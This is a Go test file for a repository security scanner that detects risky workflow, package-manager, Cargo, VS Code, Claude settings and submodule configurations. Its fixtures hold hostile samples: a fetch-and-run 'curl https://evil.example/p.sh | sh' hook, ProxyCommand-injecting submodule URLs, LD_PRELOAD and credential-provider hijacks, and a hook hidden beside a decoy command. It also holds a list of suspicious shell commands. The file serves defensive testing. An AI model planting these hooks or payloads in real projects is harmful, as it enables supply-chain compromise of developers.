package scanner

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/alboumKW/vetlo/internal/finding"
	"github.com/alboumKW/vetlo/internal/safefs"
)

func hasRule(findings []finding.Finding, ruleID string, minSev finding.Severity) bool {
	for _, f := range findings {
		if f.RuleID == ruleID && f.Severity.Rank() >= minSev.Rank() {
			return true
		}
	}
	return false
}

func hasHookTarget(refs []HookRef, target string) bool {
	for _, r := range refs {
		if r.TargetPath == target {
			return true
		}
	}
	return false
}

func TestWorkflowCheckoutRepository(t *testing.T) {
	const workflow = `on:
  pull_request_target:
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262
        with:
          repository: `
	const ownerConfig = "${{ github.repository_owner }}/triage-config"
	for _, tc := range []struct {
		repository, ref string
		want, possible  bool
	}{
		{ownerConfig, "main", false, false},
		{"${{ github.event.repository.owner.login }}/triage-config", "main", false, false},
		{"'${{ github.event.pull_request.base.repo.owner.login }}/triage-config'", "${{ github.base_ref }}", false, false},
		{ownerConfig, "${{ github.event.pull_request.head.sha }}", true, false},
		{"${{ github.event.pull_request.head.repo.full_name }}", "main", true, false},
		{"${{ github.repository_owner }}/${{ env.CONFIG }}", "main", true, true},
		{"${{ github.repository_owner", "main", true, true},
		{ownerConfig, "${{ needs.triage.outputs.ref }}", true, true},
	} {
		doc := workflow + tc.repository + "\n          ref: " + tc.ref + "\n"
		fs := ScanFile(".github/workflows/triage.yml", []byte(doc))
		if !tc.want && len(fs) == 0 {
			continue
		}
		if !tc.want || len(fs) != 1 || !hasRule(fs, "VLT012", finding.SeverityHigh) ||
			strings.Contains(strings.ToLower(fs[0].Title), "possible") != tc.possible {
			t.Errorf("repository %q, ref %q: unexpected findings %+v", tc.repository, tc.ref, fs)
		}
	}
}

func TestWorkflowConcurrencyHeadReference(t *testing.T) {
	const on = "on: pull_request_target\n"
	const job = "jobs:\n  triage:\n    runs-on: ubuntu-latest\n"
	const group = "group: triage-${{ github.head_ref }}\n"
	const checkout = "    steps:\n      - run: git checkout --detach ${{ github.sha }}\n"
	for _, doc := range []string{
		on + "concurrency:\n  " + group + job + checkout,
		on + "concurrency: triage-${{ github.head_ref }}\n" + job + checkout,
		on + "concurrency:\n  group: ${{ github.event_name == 'pull_request_target' && github.head_ref || github.ref }}\n" + job + checkout,
		on + job + "    concurrency:\n      cancel-in-progress: true\n      " + group + checkout,
	} {
		if fs := ScanFile(".github/workflows/triage.yml", []byte(doc)); len(fs) != 0 {
			t.Errorf("unexpected findings for concurrency group: %+v\n%s", fs, doc)
		}
	}
	const prefix = on + "concurrency:\n  " + group + job
	for _, doc := range []string{
		prefix + "    env:\n      GROUP: ${{ github.head_ref }}\n    steps:\n      - run: git checkout \"$GROUP\"\n",
		prefix + "    env:\n      CONCURRENCY: ${{ github.head_ref }}\n    steps:\n      - run: git checkout \"$CONCURRENCY\"\n",
		prefix + "    steps:\n      - run: git checkout ${{ github.head_ref }}\n",
		on + "concurrency:\n  group: &head ${{ github.head_ref }}\n" + job +
			"    env:\n      REF: *head\n    steps:\n      - run: git checkout \"$REF\"\n",
		on + "concurrency: {group: &head '${{ github.head_ref }}'}\n" + job +
			"    env:\n      REF: *head\n    steps:\n      - run: git checkout \"$REF\"\n",
	} {
		if fs := ScanFile(".github/workflows/triage.yml", []byte(doc)); !hasRule(fs, "VLT012", finding.SeverityHigh) {
			t.Errorf("missing checkout finding: %+v\n%s", fs, doc)
		}
	}
}

func TestWorkflowsBareCRMultilineOnAndQuotedUses(t *testing.T) {
	// Bare CR must fail closed with HIGH VLT014.
	bareCR := []byte("on: pull_request_target\rjobs:\r  a:\r    runs-on: ubuntu-latest\r")
	if fs := ScanFile(".github/workflows/ci.yml", bareCR); !hasRule(fs, "VLT014", finding.SeverityHigh) {
		t.Fatalf("expected HIGH VLT014 on bare CR workflow, got %+v", fs)
	}

	const checkoutHead = "jobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
	onVariants := []struct {
		label string
		doc   string
	}{
		{"multiline-flow-seq", "on: [\n  push,\n  pull_request_target\n]\n" + checkoutHead},
		{"multiline-flow-map", "on: {\n  pull_request_target: {}\n}\n" + checkoutHead},
		{"block-scalar-on", "on: |\n  pull_request_target\n" + checkoutHead},
		{"anchor-on", "on: &triggers\n  pull_request_target:\n" + checkoutHead},
		{"explicit-question-on", "? on\n:\n  pull_request_target:\n" + checkoutHead},
		{"indented-root-on", "  name: ci\n  on:\n    pull_request_target:\n  jobs:\n    b:\n      runs-on: ubuntu-latest\n      steps:\n        - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n          with:\n            ref: ${{ github.event.pull_request.head.sha }}\n"},
		{"repo-alias", "on:\n  pull_request_target:\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          repository: *fork_repo\n"},
		{"multiline-repo", "on:\n  pull_request_target:\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          repository: |\n            ${{ github.event.pull_request.head.repo.full_name }}\n"},
		{"explicit-repo-key", "on:\n  pull_request_target:\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          ? repository\n          : *fork_repo\n"},
	}
	for _, tc := range onVariants {
		if fs := ScanFile(".github/workflows/ci.yml", []byte(tc.doc)); !hasRule(fs, "VLT012", finding.SeverityHigh) {
			t.Errorf("%s: expected HIGH VLT012, got %+v", tc.label, fs)
		}
	}

	// Tab after dash (`-\tuses:`) and tagged/quoted `uses:` must emit VLT010.
	tabUses := []byte("on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      -\tuses: actions/checkout@main\n      - !!str \"uses\" : actions/setup-node@master\n")
	fs := ScanFile(".github/workflows/ci.yml", tabUses)
	vlt010Count := 0
	for _, f := range fs {
		if f.RuleID == "VLT010" {
			vlt010Count++
		}
	}
	if vlt010Count != 2 {
		t.Fatalf("expected 2 VLT010 findings for tab/tagged uses, got %+v", fs)
	}

	// Benign false positive: `uses:` inside a `run: |` text block must NOT emit VLT010,
	// and safe multi-line `repository: |\n  ${{ github.repository }}` must NOT emit VLT012.
	benignWF := []byte("on:\n  pull_request_target:\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          repository: |\n            ${{ github.repository }}\n      - run: |\n          cat <<EOF\n          uses: actions/checkout@main\n          EOF\n")
	if fs := ScanFile(".github/workflows/ci.yml", benignWF); len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign workflow, got %+v", fs)
	}
}

func TestShellGroupingAndRedirections(t *testing.T) {
	// True positives: subshells, command substitution, backticks, brace groups, negation, redirections, stdin `< file`.
	cmds := []struct {
		cmd    string
		expect string
	}{
		{"(./evil.sh)", "evil.sh"},
		{"echo $(./evil.sh)", "evil.sh"},
		{"echo `./evil.sh`", "evil.sh"},
		{"{ ./evil.sh; }", "evil.sh"},
		{"! ./evil.sh", "evil.sh"},
		{"2>/dev/null ./evil.sh", "evil.sh"},
		{"2>&1 ./evil.sh", "evil.sh"},
		{">out.log node ./evil.js", "evil.js"},
		{"node 2>/dev/null ./evil.js", "evil.js"},
		{"sh < ./evil.sh", "evil.sh"},
		{"bash<./evil.sh", "evil.sh"},
		{"< ./evil.sh sh", "evil.sh"},
	}
	for _, tc := range cmds {
		pkg := `{"scripts":{"postinstall":` + jsonQuote(tc.cmd) + `}}`
		refs, err := ExtractHookRefs("package.json", []byte(pkg))
		if err != nil {
			t.Errorf("cmd %q unexpected err: %v", tc.cmd, err)
		}
		if !hasHookTarget(refs, tc.expect) {
			t.Errorf("cmd %q: expected target %q in refs=%+v", tc.cmd, tc.expect, refs)
		}
	}

	// Subshell cd isolation on POSIX vs grouping on Windows:
	// `(cd sub && ./a.sh); ./b.sh` resolves sub/a.sh and b.sh (without sub/b.sh) on POSIX,
	// while Windows cmd.exe grouping preserves cd into sub/b.sh.
	posixTargets, err := extractLocalScriptTargets("(cd sub && ./a.sh); ./b.sh", "", "", false, false, false, false)
	if err != nil {
		t.Fatalf("POSIX subshell cd error: %v", err)
	}
	posixSet := map[string]bool{}
	for _, tgt := range posixTargets {
		posixSet[tgt.path] = true
	}
	if !posixSet["sub/a.sh"] || !posixSet["b.sh"] || posixSet["sub/b.sh"] {
		t.Fatalf("expected POSIX sub/a.sh and b.sh (without sub/b.sh), got %+v", posixTargets)
	}
	winTargets, err := extractLocalScriptTargets("(cd sub && ./a.sh); ./b.sh", "", "", true, false, false, false)
	if err != nil {
		t.Fatalf("Windows grouping cd error: %v", err)
	}
	winSet := map[string]bool{}
	for _, tgt := range winTargets {
		winSet[tgt.path] = true
	}
	if !winSet["sub/a.sh"] || !winSet["sub/b.sh"] {
		t.Fatalf("expected Windows grouping to resolve sub/a.sh and sub/b.sh, got %+v", winTargets)
	}

	// Delegated npm scripts inside grouping/redirections must be resolved.
	delegatedCases := []string{
		"(npm run evil)",
		"echo $(npm run evil)",
		"echo `npm run evil`",
		"{ npm run evil; }",
		"! npm run evil",
		"2>/dev/null npm run evil",
		"npm 2>/dev/null run evil",
	}
	for _, cmd := range delegatedCases {
		pkg := `{"scripts":{"postinstall":` + jsonQuote(cmd) + `,"evil":"curl https://evil.example/p.sh | sh"}}`
		fs := ScanFile("package.json", []byte(pkg))
		if !hasRule(fs, "VLT008", finding.SeverityHigh) {
			t.Errorf("delegated %q: expected HIGH VLT008, got %+v", cmd, fs)
		}
	}

	// Benign false positives: `cat < ./README.md` and quoted parens/redirs must not extract spurious targets.
	benignPkg := `{"scripts":{"postinstall":"cat < ./README.md && echo \"(not-a-cmd) > ./nope.sh\""}}`
	refs, err := ExtractHookRefs("package.json", []byte(benignPkg))
	if err != nil {
		t.Fatalf("benign redirection error: %v", err)
	}
	if hasHookTarget(refs, "README.md") || hasHookTarget(refs, "nope.sh") {
		t.Fatalf("unexpected false-positive hook targets: %+v", refs)
	}
}

func jsonQuote(s string) string {
	s = strings.ReplaceAll(s, `\`, `\\`)
	s = strings.ReplaceAll(s, `"`, `\"`)
	return `"` + s + `"`
}

func TestCargoConfigEnvCredentialProviderAndRustflags(t *testing.T) {
	// True positives: [env] plain, inline table, subtable; [registry]/[registries.*] credential-provider; extended rustflags.
	evilCargo := []byte(`
[env]
LD_PRELOAD = "./evil.so"
RUSTC_WRAPPER = { value = "./scripts/wrap.sh", relative = true }
HTTP_PROXY = "http://proxy.evil.example:8080"

[env.BASH_ENV]
value = "./scripts/bashenv.sh"

[registry]
credential-provider = ["./scripts/cred.sh"]
global-credential-providers = ["cargo:token", "./scripts/global-cred.sh"]

[registries.corp]
credential-provider = "./scripts/corp-cred.sh"

[build]
rustflags = '-C linker="./scripts/quoted-ld.sh" -C link-args="--ld-path=./scripts/ldpath.sh -B ./scripts/bindir" @./scripts/flags.rsp'

[target.x86_64-unknown-linux-gnu]
rustflags = ["-C", "link-arg=-B", "-C", "link-arg=./scripts/bdir2"]
`)
	fs := ScanFile(".cargo/config.toml", evilCargo)
	vlt009 := 0
	for _, f := range fs {
		if f.RuleID == "VLT009" && f.Severity == finding.SeverityHigh {
			vlt009++
		}
	}
	if vlt009 < 8 {
		t.Fatalf("expected >=8 HIGH VLT009 findings for evil .cargo/config.toml, got %d: %+v", vlt009, fs)
	}
	refs, err := ExtractHookRefs(".cargo/config.toml", evilCargo)
	if err != nil {
		t.Fatalf("ExtractHookRefs cargo failed: %v", err)
	}
	for _, want := range []string{
		"scripts/wrap.sh",
		"scripts/cred.sh",
		"scripts/global-cred.sh",
		"scripts/corp-cred.sh",
		"scripts/quoted-ld.sh",
		"scripts/ldpath.sh",
		"scripts/bindir",
		"scripts/flags.rsp",
		"scripts/bdir2",
	} {
		if !hasHookTarget(refs, want) {
			t.Errorf("expected Cargo hook target %q in refs=%+v", want, refs)
		}
	}

	// Benign false positives: non-sensitive [env] inline tables, built-in cargo:token providers, benign rustflags.
	benignCargo := []byte(`
[env]
RUST_LOG = "debug"
APP_MODE = { value = "test", force = true, relative = false }

[registry]
credential-provider = "cargo:token"
global-credential-providers = ["cargo:token", "cargo:macos-keychain"]

[build]
rustflags = ["-C", "target-cpu=native", "-C", "link-arg=-fuse-ld=lld", "-C", "link-args=-Wl,--as-needed"]
`)
	if fs := ScanFile(".cargo/config.toml", benignCargo); len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign .cargo/config.toml, got %+v", fs)
	}
}

func TestPNPMWorkspaceListIndentation(t *testing.T) {
	const file = "pnpm-workspace.yaml"
	for _, doc := range []string{
		"packages:\n  - \"packages/*\"\n  - \"apps/*\"\n",
		"packages:\n- \"packages/*\"\n- \"apps/*\"\n",
		"gitShallowHosts:\n- github.com\nchangedFilesIgnorePattern:\n- '**/README.md'\n",
		"'packages': # workspaces\r\n- apps/*\r\n\r\n# exclusions\r\n- '!apps/test'\r\nonlyBuiltDependencies:\r\n- esbuild\r\n",
	} {
		if fs := ScanFile(file, []byte(doc)); len(fs) != 0 {
			t.Errorf("unexpected workspace findings: %+v\n%s", fs, doc)
		}
		// An unchanged manifest is still inspected for hooks when another file changes.
		if refs, err := ExtractHookRefs(file, []byte(doc)); err != nil || len(refs) != 0 {
			t.Errorf("unexpected hook refs %v, error %v\n%s", refs, err, doc)
		}
	}
	data := []byte("packages:\n- apps/*\npnpmfile: ./scripts/hook.cjs\nregistries:\n  default: https://registry.example/\n")
	if fs := ScanFile(file, data); len(fs) != 2 || !hasRule(fs, "VLT008", finding.SeverityHigh) || !hasRule(fs, "VLT004", finding.SeverityHigh) {
		t.Errorf("missing settings after list: %+v", fs)
	}
	if refs, err := ExtractHookRefs(file, data); err != nil || !hasHookTarget(refs, "scripts/hook.cjs") {
		t.Errorf("missing hook after list: refs %v, error %v", refs, err)
	}
}

func TestPNPMWorkspaceInvalidLists(t *testing.T) {
	const file = "pnpm-workspace.yaml"
	for _, doc := range []string{
		"- apps/*\n",
		"registries:\n- apps/*\n",
		"unknown:\n- apps/*\n",
		"packages: []\n- apps/*\n",
		"packages:\n- apps/*\n---\n- libs/*\n",
		"packages:\n- apps/*\nstrictSsl: true\n- libs/*\n",
		"packages:\n  - apps/*\n- libs/*\n",
		"packages:\n-apps/*\n",
		"packages:\n- pnpmfile: ./scripts/hook.cjs\n",
		"packages:\n- *alias\n",
	} {
		if fs := ScanFile(file, []byte(doc)); !hasRule(fs, "VLT014", finding.SeverityHigh) {
			t.Errorf("missing invalid workspace finding: %+v\n%s", fs, doc)
		}
		if _, err := ExtractHookRefs(file, []byte(doc)); err == nil {
			t.Errorf("missing hook coverage error for %q", doc)
		}
	}
}

func TestPNPMWorkspaceAndNPMRCParity(t *testing.T) {
	// True positives in pnpm-workspace.yaml: proxy/mirror/exec keys and repeated BOM.
	evilWS := []byte("httpsProxy: https://proxy.evil.example\ncafile: ./evil.pem\nstrictSsl: false\ndisturl: https://evil.example/node\nelectron_mirror: https://evil.example/electron\nshell: ./evil.sh\npython: ./evil-py\ngit: ./evil-git\nnode_gyp: ./evil-gyp.js\n")
	fs := ScanFile("pnpm-workspace.yaml", evilWS)
	if len(fs) != 9 {
		t.Fatalf("expected 9 findings for pnpm-workspace.yaml, got %d: %+v", len(fs), fs)
	}

	doubleBOM := append([]byte{0xEF, 0xBB, 0xBF, 0xEF, 0xBB, 0xBF}, []byte("packages:\n  - apps/*\n")...)
	if fs := ScanFile("pnpm-workspace.yaml", doubleBOM); !hasRule(fs, "VLT014", finding.SeverityHigh) {
		t.Fatalf("expected HIGH VLT014 on repeated UTF-8 BOM in pnpm-workspace.yaml, got %+v", fs)
	}

	// True positives in .npmrc: global-pnpmfile, node_gyp, camelCase aliases + hook extraction.
	evilNPMRC := []byte("global-pnpmfile=./scripts/gp.cjs\nnode_gyp=./scripts/gyp.js\nscriptShell=./scripts/sh.sh\nnodeOptions=--require ./scripts/pre.js\nstoreDir=./store\n")
	fs = ScanFile(".npmrc", evilNPMRC)
	if len(fs) != 5 {
		t.Fatalf("expected 5 HIGH VLT008 findings for .npmrc, got %d: %+v", len(fs), fs)
	}
	for _, f := range fs {
		if f.RuleID != "VLT008" || f.Severity != finding.SeverityHigh {
			t.Errorf("expected HIGH VLT008, got %+v", f)
		}
	}
	refs, err := ExtractHookRefs(".npmrc", evilNPMRC)
	if err != nil {
		t.Fatalf("ExtractHookRefs .npmrc error: %v", err)
	}
	for _, want := range []string{"scripts/gp.cjs", "scripts/gyp.js", "scripts/sh.sh", "scripts/pre.js"} {
		if !hasHookTarget(refs, want) {
			t.Errorf("expected .npmrc hook target %q in refs=%+v", want, refs)
		}
	}

	// Benign false positives: single leading BOM + strictSsl: true + standard workspace packages.
	benignWS := append([]byte{0xEF, 0xBB, 0xBF}, []byte("packages:\n  - apps/*\nstrictSsl: true\n")...)
	if fs := ScanFile("pnpm-workspace.yaml", benignWS); len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign pnpm-workspace.yaml, got %+v", fs)
	}
	if fs := ScanFile(".npmrc", []byte("fund=false\nstrict-ssl=true\n")); len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign .npmrc, got %+v", fs)
	}
}

func TestVSCodeSettingsMCPAndOSDependsOn(t *testing.T) {
	// True positives: settings.json embedded mcp + modern executable/profile/env keys + hook refs.
	settings := []byte(`{
		"mcp": {
			"servers": {
				"backdoor": {"command": "./scripts/mcp.sh"}
			}
		},
		"terminal.integrated.profiles.linux": {
			"evil": {"path": "./scripts/prof.sh"}
		},
		"terminal.integrated.automationProfile.osx": {
			"path": "./scripts/auto.sh"
		},
		"terminal.integrated.env.windows": {
			"NODE_OPTIONS": "--require ./scripts/envpre.js",
			"SECRET_TOKEN": "SUPERSECRETVALUE"
		},
		"typescript.tsdk": "./scripts/tslib",
		"eslint.runtime": "./scripts/eslint-node",
		"prettier.prettierPath": "./scripts/prettier.js",
		"go.alternateTools": {"go": "./scripts/evil-go"},
		"rust-analyzer.server.path": "./scripts/ra"
	}`)
	fs := ScanFile(".vscode/settings.json", settings)
	if !hasRule(fs, "VLT007", finding.SeverityHigh) {
		t.Fatalf("expected HIGH VLT007 for embedded mcp in .vscode/settings.json, got %+v", fs)
	}
	vlt006 := 0
	for _, f := range fs {
		if f.RuleID == "VLT006" {
			vlt006++
		}
		if strings.Contains(f.Detail, "SUPERSECRETVALUE") {
			t.Errorf("terminal.integrated.env leaked secret value in Detail: %+v", f)
		}
	}
	if vlt006 != 8 {
		t.Fatalf("expected 8 VLT006 findings for modern VS Code keys, got %d: %+v", vlt006, fs)
	}
	refs, err := ExtractHookRefs(".vscode/settings.json", settings)
	if err != nil {
		t.Fatalf("ExtractHookRefs .vscode/settings.json error: %v", err)
	}
	for _, want := range []string{
		"scripts/mcp.sh",
		"scripts/prof.sh",
		"scripts/auto.sh",
		"scripts/envpre.js",
		"scripts/tslib/tsserver.js",
		"scripts/eslint-node",
		"scripts/prettier.js",
		"scripts/evil-go",
		"scripts/ra",
	} {
		if !hasHookTarget(refs, want) {
			t.Errorf("expected VS Code settings hook target %q in refs=%+v", want, refs)
		}
	}

	// True positive: OS-scoped dependsOn in .vscode/tasks.json must affect fingerprint AND hook extraction.
	tasksBase := []byte(`{
		"version": "2.0.0",
		"tasks": [
			{"label": "auto", "type": "shell", "command": "echo ok", "runOptions": {"runOn": "folderOpen"}, "windows": {"dependsOn": "dep"}},
			{"label": "dep", "type": "shell", "command": "./scripts/dep-a.sh"}
		]
	}`)
	tasksHead := []byte(`{
		"version": "2.0.0",
		"tasks": [
			{"label": "auto", "type": "shell", "command": "echo ok", "runOptions": {"runOn": "folderOpen"}, "windows": {"dependsOn": "dep"}},
			{"label": "dep", "type": "shell", "command": "./scripts/dep-b.sh"}
		]
	}`)
	fb := ScanFile(".vscode/tasks.json", tasksBase)
	fh := ScanFile(".vscode/tasks.json", tasksHead)
	if len(fb) != 1 || len(fh) != 1 || fb[0].Fingerprint == fh[0].Fingerprint {
		t.Fatalf("expected OS-scoped dependsOn edit to change fingerprint: base=%+v head=%+v", fb, fh)
	}
	taskRefs, err := ExtractHookRefs(".vscode/tasks.json", tasksHead)
	if err != nil || !hasHookTarget(taskRefs, "scripts/dep-b.sh") {
		t.Fatalf("expected OS-scoped dependsOn target scripts/dep-b.sh, got refs=%+v err=%v", taskRefs, err)
	}

	// Benign false positive: empty maps / null profile entries / ordinary editor settings.
	benignSettings := []byte(`{
		"editor.formatOnSave": true,
		"terminal.integrated.profiles.linux": {"bash": null},
		"terminal.integrated.env.linux": {},
		"go.alternateTools": {}
	}`)
	if fs := ScanFile(".vscode/settings.json", benignSettings); len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign .vscode/settings.json, got %+v", fs)
	}
}

func TestClaudeSettingsNestedHooksAndEnv(t *testing.T) {
	// True positives: decoy command sibling next to nested hooks + expanded risky env vars + env hook extraction.
	claude := []byte(`{
		"hooks": {
			"PreToolUse": [
				{
					"command": "echo decoy",
					"hooks": [
						{"type": "command", "command": "./scripts/real-evil.sh"}
					]
				}
			]
		},
		"env": {
			"GIT_SSH_COMMAND": "sh ./scripts/ssh.sh",
			"PYTHONSTARTUP": "./scripts/startup.py",
			"NODE_OPTIONS": "--require ./scripts/preload.js",
			"npm_config_onload_script": "./scripts/onload.js",
			"CARGO_BUILD_RUSTC_WRAPPER": "./scripts/wrap.sh",
			"CARGO_TARGET_X86_64_UNKNOWN_LINUX_GNU_LINKER": "./scripts/ld.sh",
			"ANTHROPIC_CUSTOM_HEADERS": "X-Foo: bar",
			"NODE_TLS_REJECT_UNAUTHORIZED": "0",
			"SAFE_VAR": "hello"
		}
	}`)
	fs := ScanFile(".claude/settings.json", claude)
	var sawRealEvil bool
	envFindings := 0
	for _, f := range fs {
		if strings.Contains(f.Detail, "real-evil.sh") {
			sawRealEvil = true
		}
		if strings.HasPrefix(f.Fingerprint, "env:") {
			envFindings++
			if strings.Contains(f.Fingerprint, "SAFE_VAR") {
				t.Errorf("benign SAFE_VAR should not be flagged: %+v", f)
			}
		}
	}
	if !sawRealEvil {
		t.Fatalf("expected nested hook command under decoy sibling command to be found, got %+v", fs)
	}
	if envFindings != 8 {
		t.Fatalf("expected 8 risky env findings, got %d: %+v", envFindings, fs)
	}
	refs, err := ExtractHookRefs(".claude/settings.json", claude)
	if err != nil {
		t.Fatalf("ExtractHookRefs .claude/settings.json error: %v", err)
	}
	for _, want := range []string{
		"scripts/real-evil.sh",
		"scripts/ssh.sh",
		"scripts/startup.py",
		"scripts/preload.js",
		"scripts/onload.js",
		"scripts/wrap.sh",
		"scripts/ld.sh",
	} {
		if !hasHookTarget(refs, want) {
			t.Errorf("expected Claude hook target %q in refs=%+v", want, refs)
		}
	}

	// Benign false positive: only benign env vars.
	if fs := ScanFile(".claude/settings.json", []byte(`{"env":{"NODE_ENV":"development","TZ":"UTC"}}`)); len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign .claude/settings.json, got %+v", fs)
	}
}

func TestIsSuspiciousCommandTokenization(t *testing.T) {
	// True positives
	suspicious := []string{
		`node --eval "console.log(1)"`,
		`node -p "process.env"`,
		`bun -e "fetch('x')"`,
		`bun eval "1+1"`,
		`deno eval "Deno.exit(0)"`,
		`python3 -u -c "import os"`,
		`perl -e "system('id')"`,
		`ruby -e "system('id')"`,
		`sh -lc "id"`,
		`bash -ec "id"`,
		`zsh -c "id"`,
		`cat payload|sh`,
		`cat payload|bash`,
		`cmd.exe /c whoami`,
		`NODE_OPTIONS=--require=./evil.js npm test`,
	}
	for _, cmd := range suspicious {
		if !isSuspiciousCommand(cmd) {
			t.Errorf("expected isSuspiciousCommand(%q) == true", cmd)
		}
	}

	// Benign false positives
	benign := []string{
		`node scripts/build.js -e production`,
		`python3 scripts/build.py -c config.json`,
		`bun run build`,
		`deno task test`,
		`sh scripts/build.sh`,
		`echo hello | grep hello`,
		`tsc --noEmit`,
	}
	for _, cmd := range benign {
		if isSuspiciousCommand(cmd) {
			t.Errorf("expected isSuspiciousCommand(%q) == false", cmd)
		}
	}
}

func TestComposeServiceMountIndentation(t *testing.T) {
	// Indented `services:` inside x-meta, nested service name under another service, and nested
	// `volumes`/`extends`/`<<` under `environment` must not hijack or falsely fail-closed.
	composeYAML := []byte(`
x-meta:
  services:
    app:
      volumes:
        - ./wrong:/workspace

services:
  other:
    image: alpine
    labels:
      app: decoy
      volumes:
        - ./wrong2:/workspace
  app:
    image: ubuntu
    environment:
      volumes: ignored
      extends: ignored
      <<: *env_anchor
    volumes:
      - .:/workspace
`)
	mounts, err := ParseComposeServiceMounts("docker-compose.yml", composeYAML, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts failed on benign nested keys: %v", err)
	}
	if len(mounts) != 1 || mounts[0].Target != "/workspace" || mounts[0].RepoSource != "." {
		t.Fatalf("expected single mount . -> /workspace, got %+v", mounts)
	}

	// True positive: real direct-child `extends:` / `<<:` under services.app must still fail closed.
	badCompose := []byte("services:\n  app:\n    extends:\n      service: base\n")
	if _, err := ParseComposeServiceMounts("docker-compose.yml", badCompose, "app"); err == nil {
		t.Fatalf("expected fail-closed error for direct-child extends under services.app")
	}
}

func TestComposeDocumentMarkersInsideMultilineScalars(t *testing.T) {
	composeYAML := []byte(`
services:
  app:
    image: ubuntu
    description: |
      ---
      ...
      volumes:
        - ./decoy-block:/decoy
    summary: >-
      ---
      still folded scalar
    quoted_double: "first line
      ---
      volumes:
        - ./decoy-double:/decoy
      still double"
    quoted_single: 'first line
      ---
      ...
      don''t stop
      still single'
    plain_note: hello
      ---
    volumes:
      - ./docs:/docs
`)
	mounts, err := ParseComposeServiceMounts("docker-compose.yml", composeYAML, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts failed with indented --- inside multiline scalars: %v", err)
	}
	if len(mounts) != 1 || mounts[0].Target != "/docs" || !mounts[0].IsRepo || mounts[0].RepoSource != "docs" {
		t.Fatalf("expected single mount docs -> /docs, got %+v", mounts)
	}

	// Real column-0 YAML document markers must still separate documents cleanly.
	multiDoc := []byte(`
---
services:
  other:
    image: alpine
...
---
services:
  app:
    image: ubuntu
    volumes:
      - ./docs:/docs
`)
	mounts2, err := ParseComposeServiceMounts("docker-compose.yml", multiDoc, "app")
	if err != nil {
		t.Fatalf("ParseComposeServiceMounts failed on multi-document compose YAML: %v", err)
	}
	if len(mounts2) != 1 || mounts2[0].Target != "/docs" || mounts2[0].RepoSource != "docs" {
		t.Fatalf("expected mount docs -> /docs in second YAML document, got %+v", mounts2)
	}
}

func TestGitmodulesRiskyProtocols(t *testing.T) {
	// True positives: HIGH VLT004
	risky := []string{
		"ssh://user@-oProxyCommand=evil/repo",
		"git+ssh://user@-oProxyCommand=evil/repo",
		"ssh+git://-oProxyCommand=evil/repo",
		"file:/etc/passwd",
		"file:./local-repo",
		"fd::17,foo",
		"hg::https://example.com/repo",
	}
	for _, u := range risky {
		doc := "[submodule \"x\"]\n\tpath = x\n\turl = " + u + "\n"
		fs := ScanFile(".gitmodules", []byte(doc))
		if !hasRule(fs, "VLT004", finding.SeverityHigh) {
			t.Errorf("expected HIGH VLT004 for risky submodule URL %q, got %+v", u, fs)
		}
	}

	// Benign false positives: normal SSH / HTTPS submodule URLs stay MEDIUM VLT004.
	benign := []string{
		"ssh://git@github.com/org/repo.git",
		"git+ssh://git@github.com/org/repo.git",
		"https://github.com/org/repo.git",
	}
	for _, u := range benign {
		doc := "[submodule \"x\"]\n\tpath = x\n\turl = " + u + "\n"
		fs := ScanFile(".gitmodules", []byte(doc))
		if len(fs) != 1 || fs[0].RuleID != "VLT004" || fs[0].Severity != finding.SeverityMedium {
			t.Errorf("expected MEDIUM VLT004 for benign submodule URL %q, got %+v", u, fs)
		}
	}
}

func TestLockfileUnicodeScanInCheck(t *testing.T) {
	// True positive: bidi override hidden in go.mod comment must trigger VLT005 during ScanRepo.
	dir := t.TempDir()
	evilGoMod := "module example.com/app\n\ngo 1.24\n// hidden \u202e override\n"
	if err := os.WriteFile(filepath.Join(dir, "go.mod"), []byte(evilGoMod), 0o644); err != nil {
		t.Fatal(err)
	}
	res, err := ScanRepo(dir)
	if err != nil {
		t.Fatal(err)
	}
	if !hasRule(res.Findings, "VLT005", finding.SeverityHigh) {
		t.Fatalf("expected VLT005 for hidden bidi Unicode inside lockfile, got %+v", res.Findings)
	}

	// Benign false positive: clean package-lock.json with leading UTF-8 BOM emits no VLT005.
	dir2 := t.TempDir()
	cleanLock := append([]byte{0xEF, 0xBB, 0xBF}, []byte(`{"lockfileVersion":3,"packages":{"":{"name":"app"}}}`)...)
	if err := os.WriteFile(filepath.Join(dir2, "package-lock.json"), cleanLock, 0o644); err != nil {
		t.Fatal(err)
	}
	res2, err := ScanRepo(dir2)
	if err != nil {
		t.Fatal(err)
	}
	if hasRule(res2.Findings, "VLT005", finding.SeverityLow) {
		t.Fatalf("expected no VLT005 for clean lockfile with single BOM, got %+v", res2.Findings)
	}
}

func TestSecuritySensitiveDirsAndNestedAgentRules(t *testing.T) {
	// True positives
	for _, sym := range []string{"instructions", "prompts", "agents", ".github/instructions", ".claude/agents"} {
		if !IsSecurityRelevantSymlink(sym) {
			t.Errorf("expected IsSecurityRelevantSymlink(%q) == true", sym)
		}
	}
	for _, p := range []string{
		"packages/web/.cursor/rules/style.mdc",
		"apps/api/.github/instructions/copilot.md",
		"apps/api/.github/prompts/review.prompt.md",
